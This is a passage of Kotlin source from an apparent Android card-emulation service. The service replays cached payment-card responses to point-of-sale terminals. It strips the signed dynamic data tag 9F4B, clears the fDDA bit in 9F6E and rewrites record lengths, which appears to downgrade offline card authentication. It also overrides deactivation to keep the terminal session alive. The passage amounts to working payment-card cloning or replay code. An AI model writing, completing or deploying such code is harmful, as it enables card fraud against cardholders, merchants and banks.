        hex = removeTlvFromHex(hex, "9F4B")
        if (hex.length != before4B) {
            Log.d(TAG, "🔧 READ_RECORD: removed 9F4B")
            hex = updateRecordTemplateLength(hex)
        }

        // Clear fDDA-preferred bit (0x20) from 9F6E byte 0
        val before9F6E = hex
        hex = clearBitInTlvByte(hex, "9F6E", byteIndex = 0, bitMask = 0x20)
        if (hex != before9F6E) Log.d(TAG, "🔧 READ_RECORD: 9F6E fDDA bit cleared")

        return hex
    }

    /**
     * Like updateTemplateLength but for READ_RECORD 70-template responses.
     */
    private fun updateRecordTemplateLength(hex: String): String {
        val upper = hex.uppercase()
        if (!upper.startsWith("70") || !upper.endsWith("9000")) return hex

        val content = upper.dropLast(4) // strip 9000
        val tagEnd = 2  // "70"
        val firstLenChar = content.substring(tagEnd, tagEnd + 2)
        val is2ByteLen = firstLenChar.equals("81", ignoreCase = true)
        val headerEnd = if (is2ByteLen) tagEnd + 4 else tagEnd + 2
        val valueHex = content.substring(headerEnd)
        val valueBytes = valueHex.length / 2
        val newHeader = if (is2ByteLen) {
            "70" + "81" + valueBytes.toString(16).uppercase().padStart(2, '0')
        } else {
            "70" + valueBytes.toString(16).uppercase().padStart(2, '0')
        }
        return newHeader + valueHex + "9000"
    }

    private fun isGPOCommand(hexCommand: String): Boolean {
        return hexCommand.startsWith("80A8")
    }

    private fun handleAIDCommand(hexCommand: String, startTime: Long): ByteArray {
        val extractedAID = extractAIDFromCommand(hexCommand)
        val cardTypeFromAID = if (extractedAID != null) getCardTypeFromAID(extractedAID) else "Unknown"

        Log.d(TAG, "🔍 AID: $extractedAID ($cardTypeFromAID)")

        if (shouldAcceptAID(hexCommand)) {
            Log.d(TAG, "✅ AID ACCEPTED")

            val cachedResponse = responseCache[hexCommand]
            if (cachedResponse != null) {
                aidResponded = true
                return hexToBytes(cachedResponse)
            } else {
                Log.w(TAG, "⚠️ No cached AID response")
                return hexToBytes("6A82")
            }
        } else {
            Log.d(TAG, "❌ AID REJECTED")
            return hexToBytes("6A82")
        }
    }

    private fun isAIDCommand(hexCommand: String): Boolean {
        return hexCommand.startsWith("00A40400") &&
                !hexCommand.contains("325041592E5359532E444446303100")
    }

    private fun getCommandType(hexCommand: String): String {
        return when {
            hexCommand.startsWith("00A404") && hexCommand.contains("325041592E5359532E444446303100") -> "PPSE"
            hexCommand.startsWith("00A40400") -> "AID"
            hexCommand.startsWith("80A8") -> "GPO"
            hexCommand.startsWith("00B2") -> "READ_RECORD"
            else -> "UNKNOWN"
        }
    }

    private fun updateTransactionState(hexCommand: String) {
        when (getCommandType(hexCommand)) {
            "PPSE" -> {
                if (!ppseResponded) {
                    ppseResponded = true
                    if (detectedCardType == "RUPAY") {
                        preventDeactivation = true  // ❌ TOO LATE!
                        forceStayActive = true
                    }
                }
            }
            "AID" -> {
                aidResponded = true
                Log.d(TAG, "✅ AID responded")
            }
            "GPO" -> {
                gpoResponded = true
                Log.d(TAG, "✅ GPO responded")
            }
        }
    }

    private fun findReadRecordResponse(hexCommand: String): String? {
        responseCache[hexCommand]?.let { return it }

        val patternVariations = listOf(
            hexCommand,
            hexCommand.substring(0, 8) + "00",
            hexCommand.substring(0, 10)
        )

        for (pattern in patternVariations) {
            responseCache[pattern]?.let { return it }
        }

        return null
    }

    // NUCLEAR OPTION: Complete onDeactivated override with maximum protection
    override fun onDeactivated(reason: Int) {
        val reasonText = when (reason) {
            DEACTIVATION_LINK_LOSS -> "LINK_LOSS - NFC field lost"
            DEACTIVATION_DESELECTED -> "DESELECTED - App deselected by POS"
            else -> "UNKNOWN($reason)"
        }

        Log.d(TAG, "=== HCE DEACTIVATION ATTEMPT ===")
        Log.d(TAG, "Reason: $reasonText")
        Log.d(TAG, "Connection Stability Mode: $connectionStabilityMode")
        Log.d(TAG, "Transaction In Progress: $transactionInProgress")
        Log.d(TAG, "Command Sequence: $commandSequence")

        // END transaction if it was active
        if (isTransactionMode) {
            val wasCompleted = expectedTransactionFlow.isEmpty()
            endTransaction(
                if (wasCompleted) "COMPLETED" else "INTERRUPTED",
                reasonText
            )
        }

        // ENHANCED: Universal connection stability protection
        if (connectionStabilityMode && transactionInProgress) {
            val timeSinceLastCommand = System.currentTimeMillis() - lastCommandTime

            if (timeSinceLastCommand < CONNECTION_TIMEOUT && commandSequence > 0) {
                Log.d(TAG, "🌐 CONNECTION STABILITY PROTECTION ACTIVE")
                Log.d(TAG, "🌐 Preventing premature deactivation - transaction in progress")
                Log.d(TAG, "🌐 Time since last command: ${timeSinceLastCommand}ms")
                Log.d(TAG, "🌐 Commands processed: $commandSequence")

                // Notify Flutter about blocked deactivation
                Handler(Looper.getMainLooper()).post {
                    try {
                        methodChannel?.invokeMethod("onConnectionStabilityProtection", mapOf(
                            "reason" to reason,
                            "reasonText" to reasonText,
                            "commandSequence" to commandSequence,
                            "timeSinceLastCommand" to timeSinceLastCommand,
                            "cardType" to detectedCardType,
                            "protectionActive" to connectionStabilityMode,
                            "timestamp" to System.currentTimeMillis()
                        ))
                    } catch (e: Exception) {
                        Log.e(TAG, "Error notifying Flutter: $e")
                    }
                }

                // CRITICAL: Return immediately without calling super.onDeactivated()
                return
            } else {
                Log.d(TAG, "🌐 Connection timeout reached or no commands processed")
                Log.d(TAG, "🌐 Allowing natural deactivation")
                disableConnectionStability()
            }
        }

        // EXISTING: RuPay-specific protection (unchanged)
        if (shouldPreventDeactivation()) {
            Log.d(TAG, "🔒 RUPAY DEACTIVATION BLOCKED - EXISTING PROTECTION")
            return
        }

        // Allow normal deactivation
        Log.d(TAG, "✅ ALLOWING DEACTIVATION - Connection completed or timeout")

        // Notify Flutter with full disconnect details including last APDU
        Handler(Looper.getMainLooper()).post {
            try {
                methodChannel?.invokeMethod("onHCEDeactivated", mapOf(
                    "reason" to reason,
                    "reasonText" to reasonText,
                    "cardType" to detectedCardType,
                    "timestamp" to System.currentTimeMillis(),
                    "lastCommand" to lastCommand,
                    "commandSequence" to commandSequence,
                    "totalProcessed" to commandSequence,
                    "ppseResponded" to ppseResponded,
                    "aidResponded" to aidResponded,
                    "gpoResponded" to gpoResponded
                ))
            } catch (e: Exception) {
                Log.e(TAG, "Error notifying Flutter: $e")
            }
        }

        resetTransactionState()

        Log.d(TAG, "✅ Deactivation processing complete")
    }

    // OPTIMIZED: Ultra-fast hex conversion methods
    private fun bytesToHex(bytes: ByteArray): String {
        val hexChars = CharArray(bytes.size * 2)
        for (j in bytes.indices) {
            val v = bytes[j].toInt() and 0xFF
            hexChars[j * 2] = HEX_ARRAY[v ushr 4]
            hexChars[j * 2 + 1] = HEX_ARRAY[v and 0x0F]
        }
        return String(hexChars)
    }

    private fun hexToBytes(hex: String): ByteArray {
        val len = hex.length
        val data = ByteArray(len / 2)
        var i = 0
        while (i < len) {
            data[i / 2] = ((Character.digit(hex[i], 16) shl 4) + Character.digit(hex[i + 1], 16)).toByte()
            i += 2
        }
        return data
    }
}
